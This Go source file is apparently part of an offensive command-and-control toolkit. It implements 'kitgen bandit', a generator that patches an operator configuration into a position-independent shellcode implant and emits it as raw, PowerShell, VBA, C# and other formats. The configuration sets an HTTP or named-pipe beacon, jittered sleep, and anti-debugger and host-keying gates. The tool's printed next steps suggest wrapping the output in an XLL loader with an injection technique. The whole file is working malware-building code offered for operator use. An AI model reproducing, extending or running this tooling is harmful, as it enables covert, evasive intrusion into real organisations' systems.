package main

// kitgen bandit — the Bandit shellcode generator.
//
// Bandit is the mini-implant: a ~13 KB position-independent blob that is
// taskable, extensible through loadable PIC modules, and whose authority model
// is a SHA-256 hash chain rather than a shared PSK. See pkg/bandit for the
// design and bandit-src/README.md for the honest status of every component.
//
// Verbs:
//   kitgen bandit generate    patch a built blob with an operator config
//   kitgen bandit transports  explain both planes and when each is wrong
//   kitgen bandit inspect     read the config back out of a generated artifact
//   kitgen bandit gaps        print the rest-gap ledger
//
// The operator secret is the CHAIN SEED, printed once by `generate` and never
// written to a file by this tool. Without it a generated Bandit can never be
// tasked; with it, anyone can task that Bandit.

import (
	"encoding/hex"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"

	"internal/sync-mesh/pkg/bandit"
)

func cmdBandit() {
	if len(os.Args) < 3 {
		printBanditUsage()
		os.Exit(1)
	}
	switch os.Args[2] {
	case "generate", "gen":
		banditGenerate(os.Args[3:])
	case "transports", "planes":
		goos := ""
		if len(os.Args) > 3 {
			goos = os.Args[3]
		}
		fmt.Print(bandit.Guidance(goos))
	case "inspect":
		banditInspect(os.Args[3:])
	case "gaps", "restgaps":
		fmt.Println("Bandit — what does NOT work (honesty contract):")
		for _, g := range bandit.RestGaps() {
			fmt.Printf("  - %s\n", wrapIndent(g, 76, "    "))
		}
	case "help", "-h", "--help":
		printBanditUsage()
	default:
		fmt.Fprintf(os.Stderr, "unknown bandit subcommand: %s\n\n", os.Args[2])
		printBanditUsage()
		os.Exit(1)
	}
}

func printBanditUsage() {
	fmt.Println(`kitgen bandit — mini-implant shellcode generator

  bandit generate   [options]        patch a built blob into a deployable artifact
  bandit transports [windows|linux]  what each plane is for, and when it is wrong
  bandit inspect    --in <file>      read a generated artifact's config back
  bandit gaps                        the rest-gap ledger (read this first)

generate options
  --os windows|linux          target OS (required)
  --arch x64|arm64            target arch (default x64; linux has both)
  --transport http|local      primary plane (required; see 'bandit transports')
  --fallback                  allow the other plane as a retry (needs both configured)

  http plane
    --host <h>                windows: DNS name | linux: literal IPv4 only
    --port <n>                listener port
    --path <p>                request path, e.g. /api/v1/sync

  local plane
    --pipe <p>                windows: \\.\pipe\<name> | linux: absolute AF_UNIX path

  beacon
    --sleep <ms>              base interval (default 30000)
    --jitter <pct>            0-90; implies jittered timing
    --max-blank <n>           exit after n consecutive empty beacons (0 = never)

  keying gates (pkg/evasion semantics: an unanswerable fact is SKIPPED, not failed)
    --gate-hostname <name>    run only on this host
    --gate-username <name>    run only as this user
    --gate-min-ram <mb>
    --gate-min-cpus <n>
    --gate-debugged           abort if a debugger/tracer is attached
    --gate-domain             require a domain-joined session (windows only)

  chain (tasking authority)
    --chain-len <n>           tasks this implant can receive (default 4096)
    --chain-seed <hex>        reuse an existing seed instead of a fresh one

  output
    --out <file>              artifact path (default bandit-<os>-<arch>.<ext>)
    --format <f>              one of: ` + strings.Join(bandit.FormatNames(), ", ") + `
    --name <ident>            identifier for the source-code formats
    --blob-dir <dir>          where build.sh wrote (default bandit-src/out)
    --explain                 print the transport guidance before generating

environment
  MESH_PSK                    required; the outbound key is derived from it
                              (never passed on argv)`)
}

type banditFlags struct {
	goos      string
	arch      string
	transport string
	fallback  bool
	host      string
	port      int
	path      string
	pipe      string
	sleep     int
	jitter    int
	maxBlank  int

	gHostname string
	gUsername string
	gMinRAM   int
	gMinCPUs  int
	gDebugged bool
	gDomain   bool

	chainLen  int
	chainSeed string

	out     string
	format  string
	name    string
	blobDir string
	explain bool
}

// parseBanditFlags is a hand-rolled loop for the same reason kitgen/stage.go
// has one: the flag package would want its own FlagSet per subcommand and the
// error messages get worse, not better. Every flag that takes a value consumes
// exactly one token — and a path or a pipe name is one token, unlike the shell
// command in pitfall 41, so there is no remainder case here.
func parseBanditFlags(args []string) (*banditFlags, error) {
	f := &banditFlags{
		arch: "x64",
		port: 0, sleep: 30000, chainLen: bandit.DefaultChainLen,
		format: string(bandit.FormatRaw), name: "bandit_sc",
		blobDir: bandit.DefaultOutDir,
	}
	need := func(i int, name string) (string, error) {
		if i+1 >= len(args) {
			return "", fmt.Errorf("%s needs a value", name)
		}
		return args[i+1], nil
	}
	num := func(s, name string) (int, error) {
		v, err := strconv.Atoi(s)
		if err != nil {
			return 0, fmt.Errorf("%s: %q is not a number", name, s)
		}
		return v, nil
	}

	for i := 0; i < len(args); i++ {
		a := args[i]
		var v string
		var err error
		switch a {
		case "--os", "--arch", "--transport", "--host", "--path", "--pipe", "--out",
			"--format", "--name", "--blob-dir", "--chain-seed",
			"--gate-hostname", "--gate-username",
			"--port", "--sleep", "--jitter", "--max-blank",
			"--gate-min-ram", "--gate-min-cpus", "--chain-len":
			if v, err = need(i, a); err != nil {
				return nil, err
			}
			i++
		}
		switch a {
		case "--os":
			f.goos = v
		case "--arch":
			f.arch = v
		case "--transport":
			f.transport = v
		case "--fallback":
			f.fallback = true
		case "--host":
			f.host = v
		case "--path":
			f.path = v
		case "--pipe":
			f.pipe = v
		case "--out":
			f.out = v
		case "--format":
			f.format = v
		case "--name":
			f.name = v
		case "--blob-dir":
			f.blobDir = v
		case "--chain-seed":
			f.chainSeed = v
		case "--gate-hostname":
			f.gHostname = v
		case "--gate-username":
			f.gUsername = v
		case "--gate-debugged":
			f.gDebugged = true
		case "--gate-domain":
			f.gDomain = true
		case "--explain":
			f.explain = true
		case "--port":
			if f.port, err = num(v, a); err != nil {
				return nil, err
			}
		case "--sleep":
			if f.sleep, err = num(v, a); err != nil {
				return nil, err
			}
		case "--jitter":
			if f.jitter, err = num(v, a); err != nil {
				return nil, err
			}
		case "--max-blank":
			if f.maxBlank, err = num(v, a); err != nil {
				return nil, err
			}
		case "--gate-min-ram":
			if f.gMinRAM, err = num(v, a); err != nil {
				return nil, err
			}
		case "--gate-min-cpus":
			if f.gMinCPUs, err = num(v, a); err != nil {
				return nil, err
			}
		case "--chain-len":
			if f.chainLen, err = num(v, a); err != nil {
				return nil, err
			}
		case "--help", "-h":
			printBanditUsage()
			os.Exit(0)
		default:
			if strings.HasPrefix(a, "-") {
				return nil, fmt.Errorf("unknown flag %s", a)
			}
			return nil, fmt.Errorf("unexpected argument %q", a)
		}
	}
	return f, nil
}

func banditGenerate(args []string) {
	f, err := parseBanditFlags(args)
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n\n", err)
		printBanditUsage()
		os.Exit(2)
	}
	if f.goos == "" || f.transport == "" {
		fmt.Fprintln(os.Stderr, "error: --os and --transport are required")
		fmt.Fprintln(os.Stderr, "       run `kitgen bandit transports` to choose a plane")
		os.Exit(2)
	}
	if !bandit.ValidTarget(f.goos, f.arch) {
		fmt.Fprintf(os.Stderr, "error: no target for %s/%s\n", f.goos, f.arch)
		for _, t := range bandit.Targets() {
			fmt.Fprintf(os.Stderr, "       built targets: %s\n", t)
		}
		os.Exit(2)
	}
	if !bandit.ValidFormat(f.format) {
		fmt.Fprintf(os.Stderr, "error: unknown --format %q; want one of %s\n",
			f.format, strings.Join(bandit.FormatNames(), ", "))
		os.Exit(2)
	}
	tr, err := bandit.TransportByName(f.transport)
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(2)
	}

	// The PSK never reaches argv — same rule as `kitgen stage` and
	// `kitgen generate --mode staged`.
	psk := os.Getenv("MESH_PSK")
	if psk == "" {
		fmt.Fprintln(os.Stderr, "error: $MESH_PSK is not set. The outbound key is derived from it")
		fmt.Fprintln(os.Stderr, "       (argon2id + HKDF, operator-side) and baked in; it is never on argv.")
		os.Exit(2)
	}

	if f.explain {
		fmt.Print(bandit.Guidance(f.goos))
		fmt.Println()
	}

	// Chain: the tasking authority. A fresh seed per implant unless the operator
	// explicitly reuses one.
	var chain *bandit.Chain
	if f.chainSeed != "" {
		raw, derr := hex.DecodeString(f.chainSeed)
		if derr != nil || len(raw) != 32 {
			fmt.Fprintln(os.Stderr, "error: --chain-seed must be 64 hex characters")
			os.Exit(2)
		}
		var seed [32]byte
		copy(seed[:], raw)
		chain, err = bandit.ChainFromSeed(seed, f.chainLen, 0)
	} else {
		chain, err = bandit.NewChain(f.chainLen)
	}
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(1)
	}

	agentID, err := bandit.NewAgentID()
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(1)
	}

	cfg := &bandit.Config{
		Transport: tr,
		Fallback:  f.fallback,
		Jitter:    f.jitter > 0,
		JitterPct: uint32(f.jitter),
		SleepMS:   uint32(f.sleep),
		MaxBlank:  uint32(f.maxBlank),
		Host:      f.host,
		Port:      uint16(f.port),
		Path:      f.path,
		Pipe:      f.pipe,
		ChainHead: chain.Head(),
		RegKey:    bandit.DeriveRegKey(psk),
		AgentID:   agentID,

		RequireDomain:   f.gDomain,
		AbortIfDebugged: f.gDebugged,
		Hostname:        f.gHostname,
		Username:        f.gUsername,
		MinRAMMB:        uint32(f.gMinRAM),
		MinCPUs:         uint32(f.gMinCPUs),
	}

	target := bandit.Target{OS: f.goos, Arch: f.arch}
	art, err := bandit.Generate(f.blobDir, target, cfg)
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(1)
	}

	rendered, err := bandit.Render(art.Blob, bandit.Format(f.format), f.name)
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(1)
	}

	out := f.out
	if out == "" {
		out = fmt.Sprintf("bandit-%s-%s.%s", target.OS, target.Arch, formatExt(f.format))
	}
	if err := os.WriteFile(out, rendered, 0o600); err != nil {
		fmt.Fprintf(os.Stderr, "error: write %s: %v\n", out, err)
		os.Exit(1)
	}

	abs, _ := filepath.Abs(out)
	fmt.Printf("[✓] Bandit ready  %s  %d bytes  (%d code + %d config)\n",
		target, len(art.Blob), art.CodeSize, bandit.ConfigSize)
	fmt.Printf("    Output:    %s  (%s)\n", abs, f.format)
	fmt.Printf("    SHA-256:   %s\n", art.SHA256)
	fmt.Printf("    Agent ID:  %s\n", hex.EncodeToString(agentID[:]))
	fmt.Printf("    Plane:     %s", bandit.TransportName(tr))
	if tr == bandit.TransportHTTP {
		scheme := "http"
		if f.goos == "windows" && f.port == 443 {
			scheme = "https"
		}
		fmt.Printf("  ->  %s://%s:%d%s", scheme, f.host, f.port, f.path)
	} else {
		fmt.Printf("  ->  %s", f.pipe)
	}
	if f.fallback {
		fmt.Print("   (+fallback)")
	}
	fmt.Println()
	fmt.Printf("    Entry:     offset 0, position-independent, no relocations needed\n")

	// The seed is the authority. Printed once, to the operator's terminal, and
	// never written anywhere by this tool.
	seed := chain.Seed()
	fmt.Println()
	fmt.Println("    ── TASKING AUTHORITY (store this now; it is not written to disk) ──")
	fmt.Printf("    Chain seed:  %s\n", hex.EncodeToString(seed[:]))
	fmt.Printf("    Chain state: %s\n", chain.ChainStateB64())
	fmt.Printf("    Capacity:    %d tasks, tolerating %d consecutive lost tasks\n",
		chain.Len(), bandit.MaxLostTasks)
	fmt.Println("    Without the seed this implant can never be tasked. With it, anyone can.")

	fmt.Println()
	fmt.Println("    Next:")
	if f.goos == "windows" {
		fmt.Println("      - wrap it:  loader/sc/build.sh --embed <blob> --format xll --technique pool_direct")
		fmt.Println("      - or emit a source form: --format c|ps1|cs|vba")
	} else {
		fmt.Println("      - the blob is raw PIC: mmap RW, copy, mprotect RX, jump to offset 0")
	}
	fmt.Println("      - stand up a handler that speaks the wire contract (pkg/bandit wire.go)")
	fmt.Println("      - read `kitgen bandit gaps` before deploying: the blob has never been executed")
}

func formatExt(f string) string {
	switch bandit.Format(f) {
	case bandit.FormatRaw:
		return "bin"
	case bandit.FormatHex:
		return "hex"
	case bandit.FormatBase64:
		return "b64"
	case bandit.FormatC:
		return "c"
	case bandit.FormatPS1:
		return "ps1"
	case bandit.FormatCSharp:
		return "cs"
	case bandit.FormatVBA:
		return "vba"
	case bandit.FormatNim:
		return "nim"
	case bandit.FormatRust:
		return "rs"
	case bandit.FormatEscape:
		return "txt"
	}
	return "bin"
}

func banditInspect(args []string) {
	var in, blobDir string
	blobDir = bandit.DefaultOutDir
	for i := 0; i < len(args); i++ {
		switch args[i] {
		case "--in":
			if i+1 >= len(args) {
				fmt.Fprintln(os.Stderr, "error: --in needs a path")
				os.Exit(2)
			}
			in = args[i+1]
			i++
		case "--blob-dir":
			if i+1 >= len(args) {
				fmt.Fprintln(os.Stderr, "error: --blob-dir needs a path")
				os.Exit(2)
			}
			blobDir = args[i+1]
			i++
		}
	}
	if in == "" {
		fmt.Fprintln(os.Stderr, "error: bandit inspect --in <artifact.bin> [--blob-dir <dir>]")
		fmt.Fprintln(os.Stderr, "       only the raw format can be inspected; the config offset comes")
		fmt.Fprintln(os.Stderr, "       from the build manifest, so the matching build must be present.")
		os.Exit(2)
	}
	raw, err := os.ReadFile(in)
	if err != nil {
		fmt.Fprintf(os.Stderr, "error: %v\n", err)
		os.Exit(1)
	}

	// Try each built target's manifest: the artifact does not say which it is,
	// and guessing from the size alone would be wrong the moment both targets
	// are the same length.
	for _, t := range bandit.Targets() {
		m, _, merr := bandit.LoadManifest(blobDir, t)
		if merr != nil || len(raw) != m.Size {
			continue
		}
		cfg, cerr := bandit.DecodeConfig(raw[m.CfgOffset:])
		if cerr != nil {
			continue
		}
		fmt.Printf("Bandit artifact  %s  %d bytes\n", t, len(raw))
		fmt.Printf("  plane      %s\n", bandit.TransportName(cfg.Transport))
		if cfg.Host != "" {
			fmt.Printf("  http       %s:%d%s\n", cfg.Host, cfg.Port, cfg.Path)
		}
		if cfg.Pipe != "" {
			fmt.Printf("  local      %s\n", cfg.Pipe)
		}
		fmt.Printf("  beacon     %d ms, jitter %d%%, fallback=%v, max-blank=%d\n",
			cfg.SleepMS, cfg.JitterPct, cfg.Fallback, cfg.MaxBlank)
		fmt.Printf("  agent id   %s\n", hex.EncodeToString(cfg.AgentID[:]))
		fmt.Printf("  chain head %s\n", hex.EncodeToString(cfg.ChainHead[:]))
		gates := []string{}
		if cfg.Hostname != "" {
			gates = append(gates, "hostname="+cfg.Hostname)
		}
		if cfg.Username != "" {
			gates = append(gates, "username="+cfg.Username)
		}
		if cfg.MinRAMMB > 0 {
			gates = append(gates, fmt.Sprintf("ram>=%dMB", cfg.MinRAMMB))
		}
		if cfg.MinCPUs > 0 {
			gates = append(gates, fmt.Sprintf("cpus>=%d", cfg.MinCPUs))
		}
		if cfg.AbortIfDebugged {
			gates = append(gates, "no-debugger")
		}
		if cfg.RequireDomain {
			gates = append(gates, "domain-joined")
		}
		if len(gates) == 0 {
			gates = append(gates, "none")
		}
		fmt.Printf("  gates      %s\n", strings.Join(gates, ", "))
		fmt.Println("  NOTE: the reg key is in this file. An artifact is key material.")
		return
	}
	fmt.Fprintf(os.Stderr, "error: %s does not match any built blob in %s "+
		"(wrong size, not the raw format, or unpatched)\n", in, blobDir)
	os.Exit(1)
}

func wrapIndent(s string, width int, indent string) string {
	words := strings.Fields(s)
	var sb strings.Builder
	col := 0
	for i, w := range words {
		if col > 0 && col+1+len(w) > width {
			sb.WriteString("\n" + indent)
			col = 0
		} else if i > 0 {
			sb.WriteString(" ")
			col++
		}
		sb.WriteString(w)
		col += len(w)
	}
	return sb.String()
}
